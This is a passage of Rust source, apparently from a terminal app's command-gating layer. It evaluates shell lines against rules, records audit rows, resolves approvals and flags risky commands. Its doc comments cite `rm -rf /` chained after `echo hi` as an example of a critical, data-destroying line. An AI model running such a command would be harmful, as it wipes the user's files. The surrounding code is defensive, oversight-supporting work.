    Trigger(&'a str),
}

/// What Tervin Rules makes of a command nobody has run yet.
///
/// `trigger` is the name of the trigger asking, when one is — a trigger fires from a
/// line of output with nobody present, so "who is asking" is the whole of what makes
/// the approval sheet answerable. `sequence` is set by `lib/steprunner.ts` and says that
/// module will submit this line if it is allowed. Together they are [`Asker`], which is
/// where the argument for each of the three lives; a name beats the flag, because a
/// trigger's step is a step *and* unattended, and the unattended half is the one that
/// decides the actor.
#[tauri::command]
pub async fn rules_evaluate(
    state: State<'_, Arc<AppState>>,
    command: String,
    cwd: Option<String>,
    trigger: Option<String>,
    sequence: Option<bool>,
    pane: Option<String>,
) -> Result<EvaluationResult> {
    let app = state.inner().clone();
    // Its audit rows can wait seconds for another process's lock on the database, and a
    // Tokio worker kept waiting is one that cannot carry a denial to an agent (#442).
    blocking(move || {
        // Absent reads as false, which is the arm that records nothing. A caller that
        // forgot the flag under-claims its gate; one that could not be reached at all
        // would be worse.
        let asker = match (trigger.as_deref(), sequence.unwrap_or(false)) {
            (Some(name), _) => Asker::Trigger(name),
            (None, true) => Asker::Step,
            (None, false) => Asker::Person,
        };
        evaluate_line(
            &app,
            &crate::aliases_snapshot(),
            &command,
            cwd,
            pane.as_deref(),
            asker,
        )
    })
    .await
}

/// The body of [`rules_evaluate`]: `command` put to the rules where [`line_place`] stands it.
pub fn evaluate_line(
    state: &AppState,
    aliases: &ShellAliases,
    command: &str,
    cwd: Option<String>,
    pane: Option<&str>,
    asker: Asker<'_>,
) -> Result<EvaluationResult> {
    let (host, ground) = line_place(state, cwd, pane)?;
    Ok(evaluate_action_on(
        &host,
        &state.rules,
        &state.store,
        &state.origins,
        aliases,
        command,
        &ground.cwd.clone(),
        asker,
        ground,
        &crate::publish_guard::Guard::locate,
    ))
}

/// Where a line put to the rules from the window stands, and on which host: the one place
/// [`rules_evaluate`] and [`rules_preview`] read it, so a preview answers for the place an
/// evaluation would.
///
/// A named pane stands where its shell last said it was, on the host it said: the window's
/// cwd for a pane that ssh'd away is its last local one, and this machine's project rules
/// and grants do not speak for a line that runs elsewhere (#659), as in `ctl::submit_context`.
/// A line with no Thread named stands where a Thread's worktree does (#626).
pub fn line_place(
    state: &AppState,
    cwd: Option<String>,
    pane: Option<&str>,
) -> Result<(String, rules_engine::Ground)> {
    let (cwd, host) = match pane {
        Some(id) => state
            .panes
            .read()
            .get(&PaneId::from_external(id))
            .map(|p| (p.builder.cwd().to_string(), p.builder.host().to_string()))
            .ok_or_else(|| CommandError::new("no_pane", format!("No pane {id} in this window.")))?,
        None => (
            cwd.unwrap_or_else(|| state.project_root().display().to_string()),
            LOCAL_HOST.to_string(),
        ),
    };
    let ground = if host == LOCAL_HOST {
        state.ground_at(&cwd)
    } else {
        rules_engine::Ground {
            cwd,
            ..Default::default()
        }
    };
    Ok((host, ground))
}

/// What a pane's shell reports for this machine, and what every local context carries.
const LOCAL_HOST: &str = "local";

/// What Tervin Rules would answer for a line nobody has run (spec 006 US2), the same for the
/// person in Settings and for an agent through `tervin ctl try-command`.
#[derive(Debug, Clone, Serialize)]
pub struct RulePreview {
    /// `allow`, `ask` or `deny`.
    pub decision: &'static str,
    pub reason: String,
    /// The rule that decided, when one did.
    pub rule: Option<String>,
    /// The classifier's check that asks, when no rule did.
    pub check: Option<String>,
    /// Tervin's reading of the line, observed: not what decided.
    pub risk: tervin_core::RiskAssessment,
    /// Guided mode's sentence for the line, when it has one.
    pub sentence: Option<String>,
    /// The line the rules read, when an alias changed it.
    pub expansion: Option<String>,
}

/// Put `line` to the rules as `ctx` would, holding, running and recording nothing.
pub fn preview_line(
    rules: &RulesEngine,
    aliases: &ShellAliases,
    line: &str,
    ctx: &ActionContext,
) -> RulePreview {
    let inspection = inspect_line(line, &ctx.cwd, aliases, None);
    let effective = inspection
        .expansion
        .as_ref()
        .map_or(line, |e| e.expanded.as_str());
    let preview = rules.preview(effective, ctx, tervin_core::Answering::Policy);
    let (decision, reason, check) = match preview.decision {
        Decision::Allow { reason, .. } => ("allow", reason, None),
        Decision::Deny { reason, .. } => ("deny", reason, None),
        Decision::RequireApproval { request } => (
            "ask",
            request.reason,
            preview
                .rule
                .is_none()
                .then_some(request.risk.matched_rule)
                .flatten(),
        ),
    };
    RulePreview {
        decision,
        reason,
        rule: preview.rule,
        check,
        expansion: inspection.expansion.map(|e| e.expanded),
        risk: inspection.parse.line,
        sentence: inspection.parse.explanation,
    }
}

/// Try a line against Tervin Rules from Settings, as yours, without running it.
#[tauri::command]
pub fn rules_preview(
    state: State<'_, Arc<AppState>>,
    command: String,
    cwd: Option<String>,
    pane: Option<String>,
) -> Result<RulePreview> {
    let (host, ground) = line_place(&state, cwd, pane.as_deref())?;
    let mut ctx = ActionContext::user(ground.cwd.clone()).standing_in(
        ground.worktree_root,
        ground.project_root,
        ground.home,
    );
    ctx.ground.repository = ground.repository;
    ctx.host = host;
    Ok(preview_line(
        &state.rules,
        &crate::aliases_snapshot(),
        &command,
        &ctx,
    ))
}

/// The open project's `.tervin/policy.yaml`, read now and put in force as it may be.
#[tauri::command]
pub async fn rules_project(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::project_rules::ProjectPolicy> {
    let state = state.inner().clone();
    blocking(move || Ok(crate::project_rules::reload(&state, &state.project_root()))).await
}

/// Approve the bytes of `.tervin/policy.yaml` the window showed, or withdraw (`digest: null`),
/// for the project `root` the window read it from, whichever project is open now.
#[tauri::command]
pub async fn rules_project_answer(
    window: tauri::Window,
    state: State<'_, Arc<AppState>>,
    root: String,
    digest: Option<String>,
) -> Result<crate::project_rules::ProjectPolicy> {
    from_the_main_window(&window)?;
    let state = state.inner().clone();
    blocking(move || {
        crate::project_rules::answer(&state, std::path::Path::new(&root), digest.as_deref())
    })
    .await
}

/// The body of [`rules_evaluate`], with the four things it reads passed in.
///
/// Separated for the reason [`inspect_line`] is: the claim worth testing is what a command
/// Tervin will submit leaves behind in the audit, and neither the alias snapshot — which
/// is process-wide — nor a window is any part of that.
#[allow(
    clippy::too_many_arguments,
    reason = "four collaborators and the four facts about one question; a struct here \
              would be a shape that exists only to be filled in at the one call site"
)]
pub fn evaluate_action(
    rules: &RulesEngine,
    store: &block_engine::Store,
    origins: &crate::origin::PendingOrigins,
    aliases: &ShellAliases,
    command: &str,
    cwd: &str,
    asker: Asker<'_>,
    ground: rules_engine::Ground,
) -> EvaluationResult {
    evaluate_action_on(
        LOCAL_HOST,
        rules,
        store,
        origins,
        aliases,
        command,
        cwd,
        asker,
        ground,
        &crate::publish_guard::Guard::locate,
    )
}

/// [`evaluate_action`] for a line that runs on `host`.
#[allow(
    clippy::too_many_arguments,
    reason = "evaluate_action's, the host the line runs on, and where publish-guard is"
)]
fn evaluate_action_on(
    host: &str,
    rules: &RulesEngine,
    store: &block_engine::Store,
    origins: &crate::origin::PendingOrigins,
    aliases: &ShellAliases,
    command: &str,
    cwd: &str,
    asker: Asker<'_>,
    ground: rules_engine::Ground,
    publish_guard: &dyn Fn() -> Option<crate::publish_guard::Guard>,
) -> EvaluationResult {
    let expansion = aliases.expand_command_line(command);
    let effective = if expansion.changed() {
        expansion.expanded.as_str()
    } else {
        command
    };

    // Two of the three arms are the user, and that is the settled answer rather than a
    // gap: a `.tervin/` step is asked for by the person who read every line of the
    // sequence and pressed Run. See [`Asker`], and docs/ARCHITECTURE.md for the argument.
    let mut ctx = match asker {
        Asker::Trigger(name) => ActionContext::trigger(name, cwd),
        Asker::Step | Asker::Person => ActionContext::user(cwd),
    }
    .standing_in(ground.worktree_root, ground.project_root, ground.home);
    ctx.ground.repository = ground.repository;
    ctx.host = host.to_string();
    // Before the request can be held: a person may answer it at once, and the answer's row
    // has to come after this one (#502). Who writes it, and why, is said below.
    if !matches!(asker, Asker::Person) {
        let _ = store.append_audit(
            None,
            &ctx.actor,
            effective,
            "requested",
            None,
            Some("tervin"),
            None,
            None,
            None,
        );
    }
    // A trigger's or step's request is parked as it is held, before any resolver can take it,
    // so the approval that follows reaches the dispatch it allows (#306).
    let trigger = match asker {
        Asker::Trigger(name) => Some(name),
        Asker::Step | Asker::Person => None,
    };
    // Spec 026 FR-002, as the arbiter does for an agent: before the rules, so a refusal holds
    // nothing. Only here, where the repository it reads is the one the line runs in.
    let scanned = (host == LOCAL_HOST && crate::publish_guard::scans(effective))
        .then(publish_guard)
        .flatten()
        .and_then(|guard| {
            let shown = serde_json::json!({ "command": effective });
            guard.check("Bash", &shown, cwd, crate::publish_guard::BUDGET)
        });
    let refused_by = scanned.as_ref().map(|refused| refused.authority.clone());
    let mut decision = if let Some(refused) = scanned {
        Decision::Deny {
            reason: refused.reason,
            matched_rule: None,
        }
    } else if matches!(asker, Asker::Person) {
        rules.evaluate(effective, ActionKind::Command, &ctx)
    } else {
        rules.evaluate_waiting(
            effective,
            ActionKind::Command,
            None,
            &ctx,
            tervin_core::Answering::Policy,
            |request| {
                origins.park(request.id.as_str(), trigger, command, cwd, |id| {
                    rules.is_pending(&tervin_core::RequestId::from_external(id))
                })
            },
        )
    };

    let mut origin = None;

    // Written for the two askers whose allow Tervin acts on by writing bytes into a pane,
    // and the asymmetry with the third is the point rather than an omission.
    //
    // For a trigger it is the only record that anything was ever proposed, because a
    // trigger asks with nobody watching. For a step somebody *is* watching, and the row
    // exists for a different reason: those bytes become a Block and a Block becomes a
    // ledger Run, and until this row existed that Run said `Gate::Ungated` — *no rule
    // asked about this* — beside a command Tervin had held and enforceably allowed. An
    // under-claim is still a false sentence in the one table this product asks to be
    // believed about. `Asker::Person` writes nothing because nothing follows from its
    // allow that anybody could later be misled about; the variant's own doc comment is
    // where that cost is stated.
    //
    // The same two rows `TervinArbiter` writes for an agent, and in the same words.
    //
    // Nothing is written for `RequireApproval`: the decision is still the user's at
    // that point, and `rules_resolve` records it when they make it. A row saying
    // "held" here would be Tervin recording a decision nobody had taken.
    if !matches!(asker, Asker::Person) {
        // The answer, in the words the arbiter uses for an agent's. `recorded` is where it
        // landed, and the ledger reads the gate for this command back out of that row —
        // so the Run says which decision let it through instead of `Ungated`, which is
        // what it said while the row was unreachable.
        let decided = match &decision {
            Decision::Allow { reason, .. } => Some(("allowed", reason.clone())),
            // A scan's report by its first line, as spec 026 has it.
            Decision::Deny { reason, .. } if refused_by.is_some() => Some((
                "denied",
                reason.lines().next().unwrap_or_default().to_string(),
            )),
            Decision::Deny { reason, .. } => Some(("denied", reason.clone())),
            Decision::RequireApproval { .. } => None,
        };
        let recorded = decided.and_then(|(verdict, reason)| {
            store
                .append_audit(
                    None,
                    "tervin",
                    effective,
                    "decided",
                    Some(verdict),
                    Some(refused_by.as_deref().unwrap_or("tervin")),
                    None,
                    None,
                    Some(&reason),
                )
                .ok()
        });
        // Tervin sends this itself, so not unrecorded (#587).
        if matches!(decision, Decision::Allow { .. }) && recorded.is_none() {
            decision = Decision::Deny {
                reason: crate::recorder::NOT_RECORDED.to_string(),
                matched_rule: None,
            };
        }

        // The other half of the record, and the half the ledger reads. The audit rows say
        // who asked and what they were told; this says which command *may* be about to be
        // sent, so that when the bytes go out the Run written at the end of them can
        // reach the decision that let it through — and, for a trigger, be filed under the
        // trigger rather than under the user.
        //
        // After the decision rather than before it, which is a change of order and not of
        // behaviour: nothing depended on the old one, and writing the row first is what
        // lets the origin carry its id. The stamp only has to precede the line reaching a
        // pane, which is a whole renderer away.
        //
        // Gated and not dispatched, which is the distinction the whole of `origin.rs` is
        // built on: this function is the gate, and between it and the pty is a renderer
        // that can still refuse — `lib/steprunner.ts` re-checks the line, the pane and the
        // cancellation flag after the allow, and any of those can end the run with nothing
        // written. An origin recorded as a dispatch here would sit with a trigger's name on
        // it waiting for the command the user then runs themselves, which is a person's
        // command under something else's name. `pty_write` promotes it when the write
        // actually happens.
        //
        // Only on `Allow`: a denial sends nothing, and a request held for a person was
        // parked above and becomes its origin when `resolve_request` records the approval.
        //
        // `command` and not `effective`: the gate reads the expansion because the risk of
        // `deploy` is the risk of what `deploy` runs, but the pane is sent the words that
        // were written and `preexec` reports those. Matching on the expansion would find
        // nothing for every aliased command.
        if matches!(decision, Decision::Allow { .. }) {
            let at = tervin_core::now();
            origin = match asker {
                // The name is what makes the ledger's *Who* column say something other
                // than `human` about work nobody was present for.
                Asker::Trigger(name) => {
                    Some(origins.gated_for_trigger(name, command, cwd, recorded.as_deref(), at))
                }
                // A step is the user and stays the user. The origin it leaves names
                // `Actor::Human`, which is the value the ledger reaches for a Block
                // nothing claimed — so this settles the gate and cannot move the name.
                Asker::Step => {
                    Some(origins.gated_for_a_step(command, cwd, recorded.as_deref(), at))
                }
                // Nothing was recorded for a person, so nothing reaches here. Spelled out
                // rather than caught by a wildcard, because a fourth asker added above
                // has to answer this question too.
                Asker::Person => None,
            };
        }
    }

    EvaluationResult {
        decision,
        expansion: expansion.changed().then_some(expansion),
        origin,
    }
}

/// What Tervin Rules makes of a line that has been typed but not run.
///
/// The parse and the tiers are the classifier's own, and `expansion` is set when an
/// alias meant the classifier read something other than what is on the screen.
///
/// The flattened parse carries `explanation`, which is the one sentence Guided mode may
/// draw and is usually `null`. It is on the parse rather than beside it because it is
/// derived from that parse and nothing else — see `rules_engine::explain`.
#[derive(Debug, Serialize)]
pub struct CommandInspection {
    #[serde(flatten)]
    pub parse: rules_engine::LineParse,
    /// Set when an alias changed what would actually run.
    pub expansion: Option<shell_integration::Expansion>,
    /// What the tiers above were read without.
    ///
    /// Empty on a machine whose shell answered and whose line uses nothing Tervin
    /// declines to emulate. Each sentence names a thing that was not taken into
    /// account, because an empty alias table means either "you have no aliases" or
    /// "Tervin could not read them", and the second one makes every tier here a tier
    /// for a line that may not be the one that runs. Settings draws the same
    /// distinction for agent accounts; a strip that classifies `deploy` as typed while
    /// the shell would have expanded it is the same omission with a worse consequence.
    pub caveats: Vec<String>,
}

/// Read a typed command line the way the classifier reads it, without running it.
///
/// The completion menu draws this above its candidates: the commands the line splits
/// into, what each one's program and arguments are, and the tier the rules engine
/// gives each. It exists because a line is easiest to reconsider before Return, and
/// there is nothing else in the interface that says `echo hi && rm -rf /` is two
/// commands and one of them is critical.
///
/// **Every assessment comes back unenforceable, and that is the whole honesty of the
/// surface.** [`rules_engine::classify`] marks an assessment enforceable to mean
/// Tervin *can* hold a gate for that kind of action — true of an agent's tool calls,
/// which go through [`crate::state::TervinArbiter`] and can be refused. Nothing gates
/// what a user types into their own shell: the bytes go to a pty and the shell runs
/// them. Passing the classifier's `true` through to a strip drawn above a prompt would
/// present an observation as a gate, so this is the caller `classify`'s own comment
/// names — the one that only observes, and says so.
///
/// Aliases are expanded first, for the reason [`rules_evaluate`] expands them: the risk
/// of `deploy` is entirely the risk of what `deploy` is aliased to. The expansion is
/// returned rather than quietly applied, because a parse of a line the user cannot see
/// is worse than no parse.
///
/// **The three things the alias snapshot knows that the classifier cannot.** A shell
/// function is not expandable and reads as an unknown binary; a global alias is a word
/// Tervin declines to substitute; and an alias table that could not be read at all is an
/// empty table, indistinguishable from a machine with no aliases. Each of those makes
/// the tier below it a tier for a line other than the one that will run, so each is said
/// out loud — in a command's own reasons for the first, and in `caveats` for the rest.
///
/// Cheap enough to answer inline: a split, a tokenise and a table of rules over one
/// line of text, with no process, no database and no filesystem behind it.
#[tauri::command]
pub fn command_inspect(
    state: State<'_, Arc<AppState>>,
    line: String,
    cwd: Option<String>,
) -> CommandInspection {
    // An empty string is a pane that has not learned its directory yet, not a
    // directory — the same case `shell_complete` guards, and the same fallback.
    let cwd = cwd
        .filter(|c| !c.is_empty())
        .unwrap_or_else(|| state.project_root().display().to_string());

    // Spec 054, FR-028: nothing records a pane's environment, so the strip reads no
    // repository and passes no execution evidence in 054.
    inspect_line(&line, &cwd, &crate::aliases_snapshot(), None)
}

/// The body of [`command_inspect`], with the two things it reads passed in.
///
/// Separated so the claim that matters here can be tested without a window: the
/// aliases are a process-wide snapshot and the project root lives in `AppState`, and
/// neither is what these assertions are about.
///
/// `execution` is where the line will run, as a caller observed it (spec 054, FR-028):
/// with it, the rules engine may read the repository there for `git checkout <name>`.
/// Every caller passes `None` in 054, because nothing records a pane's environment yet;
/// recording it is a change to the shell-integration hooks with its own plan and review.
pub fn inspect_line(
    line: &str,
    cwd: &str,
    aliases: &ShellAliases,
    execution: Option<&rules_engine::Execution>,
) -> CommandInspection {
    let expansion = aliases.expand_command_line(line);
    let effective = if expansion.changed() {
        expansion.expanded.as_str()
    } else {
        line
    };

    let mut parse = match execution {
        Some(context) => rules_engine::inspect_in(effective, context),
        None => rules_engine::inspect(effective, cwd),
    };

    // A shell function is not an alias and does not expand: its body is code inside the
    // user's shell, which Tervin cannot read. The classifier meets an unknown program
    // and finds nothing to say, and "nothing to say" drawn as `low` is the classifier's
    // own module doc read backwards — uncertainty reported as safety. `deploy() {
    // kubectl apply --context prod; }` is the case: a function, so no expansion, and a
    // strip that stayed quiet about it would be quietest about the worst line.
    for command in &mut parse.commands {
        if aliases.is_function(&command.program) {
            let reason = format!(
                "`{}` is a shell function. Tervin cannot read its body, so what it runs is unknown.",
                command.program
            );
            note_unknown(&mut command.risk, &reason);
            note_unknown(&mut parse.line, &reason);
        }
    }

    // Read again, because the line the classifier explained is no longer the line this
    // function is returning. `rules_engine::inspect` answered for a `cd` it took to be
    // the builtin; if `cd` is a shell function on this machine, the calm sentence it
    // produced describes a program that is not the one that will run. Re-reading the
    // parse after the unknowns are folded in makes that case fall to no sentence, which
    // is the only honest answer available — and it costs a table lookup over one line.
    parse.explanation = rules_engine::explain(&parse);

    let caveats = inspection_caveats(&parse, aliases);

    mark_observed(&mut parse.line);
    for command in &mut parse.commands {
        mark_observed(&mut command.risk);
    }

    CommandInspection {
        parse,
        expansion: expansion.changed().then_some(expansion),
        caveats,
    }
}

/// Fold something Tervin could not read into an assessment of what it could.
///
/// Never downgrades. A line that runs a shell function *and* `rm -rf /` is still
/// critical; the unknown is added to what is known rather than replacing it. `Moderate`
/// is the floor because it is what `classify` already uses for a command whose effects
/// it cannot see, and a second answer to the same question would be a second classifier.
fn note_unknown(risk: &mut tervin_core::RiskAssessment, reason: &str) {
    risk.level = risk.level.max(tervin_core::RiskLevel::Moderate);
    if !risk.reasons.iter().any(|r| r == reason) {
        risk.reasons.push(reason.to_string());
    }
    let effect = "Unknown: Tervin could not inspect this action.";
    if !risk.side_effects.iter().any(|e| e == effect) {
        risk.side_effects.push(effect.to_string());
    }
}

/// What the classification could not take into account, in sentences that name a cause.
///
/// Both of these are cases where the strip would otherwise be confidently describing a
/// line other than the one that will run, with nothing on screen to say so.
fn inspection_caveats(parse: &rules_engine::LineParse, aliases: &ShellAliases) -> Vec<String> {
    let mut out = Vec::new();

    if !aliases.enumerated {
        // The failure this covers is silent by construction: an unrecognised `$SHELL`
        // or an rc file that outlasts the enumeration timeout both leave an empty map,
        // and an empty map expands nothing. The tier would then be the tier of the word
        // the user typed — which is the exact failure expansion exists to prevent.
        out.push(
            "Tervin could not read your shell aliases, so this line was classified exactly as \
             typed. This is not the same as having none."
                .to_string(),
        );
        // And whatever went wrong, verbatim rather than summarised: the note names the
        // shell and the cause, which is the only thing that distinguishes a timeout from
        // a `$SHELL` Tervin does not recognise. Only when enumeration failed — the notes
        // a *successful* read leaves behind describe the table rather than this line, and
        // a caveat that appears under every line is one people learn to stop reading.
        out.extend(aliases.notes.iter().cloned());
    }

    if !aliases.global_aliases.is_empty() {
        // zsh global aliases substitute a word in *any* position, and `shell-integration`
        // deliberately does not emulate them — guessing at where they apply would be
        // worse than not trying. What it can do is say the word is one, and what it
        // stands for, so the user can see that the tier was read without it.
        for word in parse
            .commands
            .iter()
            .flat_map(|c| {
                std::iter::once(c.program.as_str())
                    .chain(c.arguments.iter().map(|a| a.text.as_str()))
            })
            .collect::<std::collections::BTreeSet<_>>()
        {
            if let Some(value) = aliases.global_aliases.get(word) {
                out.push(format!(
                    "`{word}` is a zsh global alias for `{value}`. Tervin does not apply global \
                     aliases, so the tiers above were read without it."
                ));
            }
        }
    }

    out
}

/// Mark an assessment as the observation it is.
///
/// One line, and it is the difference between describing a command and claiming to
/// stand between the user and it.
fn mark_observed(risk: &mut tervin_core::RiskAssessment) {
    risk.enforceable = false;
}

/// Answer a permission from the approval sheet.
///
/// `async` since slice 18.4b, and for one reason: with Touch ID turned on this call waits
/// for a person to put a finger on a sensor, and a synchronous `#[tauri::command]` runs
/// wherever Tauri chooses to run one. Blocking that thread for the length of a biometric
/// prompt is a window that stops painting while the prompt is up — at the moment somebody
/// is looking at Tervin to see what their decision did. `spawn_blocking` puts the wait on
/// a worker instead. The body is unchanged and is still [`resolve_request`], which is what
/// keeps this the same decision the banner and the menu bar extra take.
#[tauri::command]
pub async fn rules_resolve(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    window: tauri::Window,
    request_id: String,
    outcome: ApprovalOutcome,
) -> Result<serde_json::Value> {
    let shared = state.inner().clone();
    let id = request_id.clone();
    let answer = blocking(move || Ok(resolve_request(&shared, &id, outcome, "user"))).await?;
    // Every other workspace window's sheet asked the same question, and a sequence held in
    // one of them waits on this answer (#330). Told as a banner's answer is told, and only
    // for a decision: the window that asked reads it from this return instead.
    if answer["result"].as_str().is_some_and(told_to_other_windows) {
        let payload = serde_json::json!({
            "requestId": request_id,
            "result": answer["result"],
            "command": answer["command"],
            "origin": answer["origin"],
            "notice": serde_json::Value::Null,
            "via": serde_json::Value::Null,
        });
        for label in app.webview_windows().into_keys() {
            if crate::window::is_workspace(&label) && label != window.label() {
                let _ = app.emit_to(label, APPROVAL_RESOLVED_EVENT, &payload);
            }
        }
    }
    Ok(answer)
}

/// Whether an answer from one window is told to the others: each that took the request out of the
/// pending set, so no window goes on offering it (#501).
fn told_to_other_windows(result: &str) -> bool {
    matches!(result, "approved" | "denied" | "re_evaluate" | UNDELIVERED)
}

/// The body of [`rules_resolve`], reachable without a webview.
///
/// Split out for the reason [`set_color_scheme`] and [`evaluate_action`] are — a
/// `State` cannot be built outside a running app — and for one that is specific to
/// this command. Spec 18 wants a permission answered from a notification banner and
/// from a menu bar extra, and neither of those is a webview call, so neither can invoke
/// a `#[tauri::command]`. The alternative to this seam is a second decision path, which
/// would mean a second set of audit rows, a second reading of `interceptable`, and two
/// places that could drift on what a denial means. There is one path and every surface
/// runs it.
///
/// Both rows are queued inside this function rather than by the caller, and that placement
/// is the point: they are the whole of what makes a decision reviewable afterwards, and a
/// caller that had to remember to write them is a caller that can forget. It returns once
/// they have been attempted. `ReEvaluate` and `Unknown` write nothing on purpose — an edit has
/// not been decided on yet, and an id the engine is not holding is a surface answering
/// late, not a decision.
///
/// Slice 18.4b added the one thing above the engine call, and its placement is the same
/// argument: [`confirm_high_risk`] runs here rather than in the sheet, so the banner and
/// the menu bar extra cannot be two ways around it.
///
/// `actor` is who the two audit rows say decided: `"user"` from every surface in this
/// window, and the `external tool “<name>”` frame from the control socket (spec 030), whose
/// name is the caller's own claim. Written into the rows and nowhere else, so who answered
/// cannot change what the answer does.
///
/// Returns what the renderer reads: the outcome as a word, and the command to run when
/// the decision produced one.
pub fn resolve_request(
    state: &Arc<AppState>,
    request_id: &str,
    outcome: ApprovalOutcome,
    actor: &str,
) -> serde_json::Value {
    let id = tervin_core::RequestId::from_external(request_id);

    // Before `RulesEngine::resolve`, whose first act is to take the request out of the
    // pending set. A confirmation asked after that point would have already destroyed the
    // thing a refusal exists to leave standing — the request still waiting, for the same
    // decision to be taken again.
    //
    // `None` is a request the engine is not holding, which the arm below already answers
    // as `unknown`: there is nothing to gate and nothing to run.
    let mut touch_id = false;
    if let Some(request) = pending_request(state, &id) {
        // An answer a once-only request does not take is refused before anyone is asked
        // for a fingerprint: confirming an answer that cannot be put through would ask
        // for a touch and then say no anyway. `resolve` checks again under its lock,
        // which is the check that holds.
        if request.once_only {
            if let Some(reason) = rules_engine::once_only_refusal(&outcome) {
                return serde_json::json!({ "result": ONCE_ONLY, "command": null, "reason": reason });
            }
        }
        match confirm_high_risk(state, &request, &outcome) {
            Ok(confirmed) => touch_id = confirmed,
            Err(refusal) => return refusal,
        }
    }

    // Before the hold is released: the call the answer is about, written on its rows (#303).
    let call = state.holds.call(&id);
    let (result, granted) = state.rules.resolve_held(&id, outcome);
    // Settled by the one resolver that took the request from the engine, never by another
    // that found it gone (#306).
    let parked = match &result {
        rules_engine::ResolveResult::Approved { .. }
        | rules_engine::ResolveResult::Denied { .. }
        | rules_engine::ResolveResult::ReEvaluate { .. } => {
            crate::state::withdraw_banner(&state.recorder, &id, crate::macos::notify::withdraw);
            state.origins.unpark(id.as_str())
        }
        _ => None,
    };

    let (kind, command, origin) = match &result {
        rules_engine::ResolveResult::Approved {
            request,
            command,
            scope,
        } => {
            // What the person alone was shown while it waited is not kept (044 D10).
            let mut kept = request.risk.clone();
            kept.reasons
                .retain(|reason| !reason.starts_with(crate::ctl::SHOWN_NOT_KEPT));
            let row = AuditRecord {
                scope: Some(scope.label().to_string()),
                risk: serde_json::to_string(&kept).ok(),
                detail: touch_id.then(|| TOUCH_ID_CONFIRMED.to_string()),
                call_id: call.clone(),
                ..audit_row(
                    request.thread_id.as_ref(),
                    actor,
                    &request.action,
                    "decided",
                    Some("approved"),
                )
            };
            // Wake the agent, if one is blocked on this, in the job that writes the row: an
            // approval waits for its row (the owner's rule of 2026-12-10), so nothing may run
            // on one Tervin has not tried to record, and nothing between the two moves it past
            // the hold's end. A job that panicked is answered no rather than left waiting (#502).
            // A grant wider than once goes in force in the same job, after the row is attempted
            // and before the agent is woken: one whose job panicked leaves none (#609), one the
            // agent did not hear leaves none (#621), and one SQLite refused stands, as the
            // person's approval does (#587).
            // What the approval owes if its adapter never says the agent heard it. It carries the
            // approval's scope, so it is read as about the approval and no refusal (#688).
            let unheard = AuditRecord {
                detail: Some(UNDELIVERED_APPROVAL.to_string()),
                scope: Some(scope.label().to_string()),
                call_id: call.clone(),
                ..audit_row(
                    request.thread_id.as_ref(),
                    "tervin",
                    &request.action,
                    "decided",
                    Some(UNDELIVERED),
                )
            };
            // What it is followed by when the agent had stopped waiting, or gone: the record and
            // the person are told it did not hear this, rather than left with `approved` (#500,
            // #501).
            let late = AuditRecord {
                detail: Some(UNDELIVERED_DETAIL.to_string()),
                scope: Some(scope.label().to_string()),
                call_id: call.clone(),
                ..audit_row(
                    request.thread_id.as_ref(),
                    "tervin",
                    &request.action,
                    "decided",
                    Some(UNDELIVERED),
                )
            };
            let browse = request
                .action
                .starts_with(&format!("{} ", crate::cli::VERB_BROWSER_ACT));
            let heard = Arc::new(std::sync::atomic::AtomicBool::new(false));
            let (rules, holds, waking, told) = (
                Arc::clone(&state.rules),
                Arc::clone(&state.holds),
                id.clone(),
                Arc::clone(&heard),
            );
            let recorded = state.recorder.start(move |rows| {
                let recorded = rows.record(row);
                // A preview action is not done on an approval the audit does not hold (044 D10):
                // the person's other approvals stand unrecorded (#587).
                let unkept_browse = recorded.is_err() && browse;
                let deliver = || {
                    holds.release(
                        &waking,
                        if unkept_browse {
                            crate::state::HeldAnswer::Denied {
                                reason: BROWSE_NOT_RECORDED.to_string(),
                            }
                        } else {
                            crate::state::HeldAnswer::Approved
                        },
                    )
                };
                // Where the adapter reports delivery, a grant waits for its word that the agent
                // heard the approval (#687): owed before the agent is woken, so its report finds
                // it, and taken back if the approval reached nobody, unless a quit wrote it.
                let (heard, unwritten) = if holds.reports(&waking) {
                    let owed = holds.owe(waking.clone(), granted, unheard);
                    let heard = deliver();
                    match owed {
                        Ok(()) => (heard, (!heard && holds.disown(&waking)).then_some(late)),
                        // Quitting: no report comes in time to say the agent heard it (#688).
                        Err(unheard) => (heard, Some(if heard { *unheard } else { late })),
                    }
                } else {
                    let heard = match granted {
                        Some(granted) => rules.put_in_force_if(granted, deliver),
                        None => deliver(),
                    };
                    (heard, (!heard).then_some(late))
                };
                // In this job, which a quit waits for (#688).
                if let Some(row) = unwritten {
                    rows.audit(row);
                }
                told.store(heard, std::sync::atomic::Ordering::SeqCst);
                recorded
            });
            let outcome = recorded.wait();
            let answered = match &outcome {
                None => {
                    let reason = crate::recorder::NOT_RECORDED.to_string();
                    state
                        .holds
                        .release(&id, crate::state::HeldAnswer::Denied { reason });
                    ("denied", None, None)
                }
                Some(recorded) if heard.load(std::sync::atomic::Ordering::SeqCst) => {
                    // Gated under the approval's row, stamped before the runner can write it.
                    let decision = recorded.as_ref().ok().map(String::as_str);
                    let origin = parked
                        .map(|parked| state.origins.approved(parked, decision, tervin_core::now()));
                    ("approved", Some(command.clone()), origin)
                }
                // Its `undelivered` row was written in the job.
                Some(_) => (UNDELIVERED, None, None),
            };
            // After the row, so no watcher hears of a decision Tervin has not tried to record.
            state.blocks.events.approval_answered(
                request_id,
                answered.0,
                actor,
                request.thread_id.as_ref().map(|t| t.as_str()),
            );
            // A person's own decision stands unrecorded, and they are told (#587): a scope
            // wider than once is granted, and refusing would overrule them. One the agent did not
            // hear granted nothing and ran nothing, so nothing of it stood (#500).
            if let (Some(Err(why)), "approved") = (outcome, answered.0) {
                return serde_json::json!({
                    "result": answered.0,
                    "command": answered.1,
                    "origin": answered.2,
                    "notice": crate::recorder::approval_not_recorded(&why),
                });
            }
            answered
        }
        rules_engine::ResolveResult::Denied { request, reason } => {
            let row = AuditRecord {
                detail: Some(reason.clone()),
                call_id: call.clone(),
                ..audit_row(
                    request.thread_id.as_ref(),
                    actor,
                    &request.action,
                    "decided",
                    Some("denied"),
                )
            };
            let recorded = state.recorder.start(move |rows| rows.record(row).is_ok());
            // Woken without waiting for that. A denial may reach the agent before it is
            // recorded, and the row could outlast its hook, which would then let the tool
            // run.
            state.holds.release(
                &id,
                crate::state::HeldAnswer::Denied {
                    reason: reason.clone(),
                },
            );
            // Delivered already, so whether its row was written changes nothing here but
            // what the window may say about it: "recorded in the audit" only when it was.
